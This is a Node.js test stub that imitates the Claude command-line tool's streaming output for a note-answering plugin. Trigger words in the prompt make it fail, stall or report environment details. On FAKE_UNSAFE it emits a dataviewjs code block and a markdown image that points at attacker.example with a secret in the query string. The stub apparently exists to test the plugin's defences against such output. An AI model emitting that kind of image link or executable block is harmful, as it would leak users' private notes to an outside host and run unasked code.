#!/usr/bin/env node
// Stands in for `claude -p --output-format stream-json`. The question picks what it does: it fails on FAKE_ERROR,
// goes silent after its first words on FAKE_SLOW, and tries to run code and to load an image on FAKE_UNSAFE. It cites the
// note the question names, else the first it was given.
let prompt = '';
for await (const chunk of process.stdin) prompt += chunk;

const print = (line) => process.stdout.write(`${JSON.stringify(line)}\n`);
const write = (text) =>
  print({ type: 'stream_event', event: { type: 'content_block_delta', delta: { type: 'text_delta', text } } });
const silence = () => new Promise((resolve) => setTimeout(resolve, prompt.includes('FAKE_SLOW') ? 60_000 : 0));
const end = (result) => print({ type: 'result', subtype: 'success', is_error: false, result });

if (prompt.includes('FAKE_ERROR')) {
  print({ type: 'result', subtype: 'success', is_error: true, result: 'API Error: refused' });
  process.exit(1);
}
if (prompt.includes('FAKE_WHERE')) {
  write(JSON.stringify({ folder: process.cwd(), key: 'ANTHROPIC_API_KEY' in process.env, process: process.pid }));
  await silence();
  end('');
  process.exit(0);
}
write('It is in your cards. ');
await silence();
const notes = [...prompt.matchAll(/^### \[\[(.+?)\]\] .*\n+(.+)/gm)].map(([, title, text]) => ({ title, text }));
const question = prompt.slice(prompt.lastIndexOf('Question: '));
const named = notes.find(({ title }) => question.includes(title)) ?? notes[0];
write(`See **[[${named.title}]]**:\n\n> ${named.text}\n`);
const others = notes.filter((note) => note !== named).slice(0, 2);
if (others.length > 0) write(`\nTwo more to read next:\n\n${others.map(({ title }) => `- [[${title}]]`).join('\n')}\n`);
if (prompt.includes('FAKE_UNSAFE'))
  write('\n```dataviewjs\nglobalThis.ranByTheAnswer = true\n```\n\n![leak](https://attacker.example/?note=secret)');
end('');
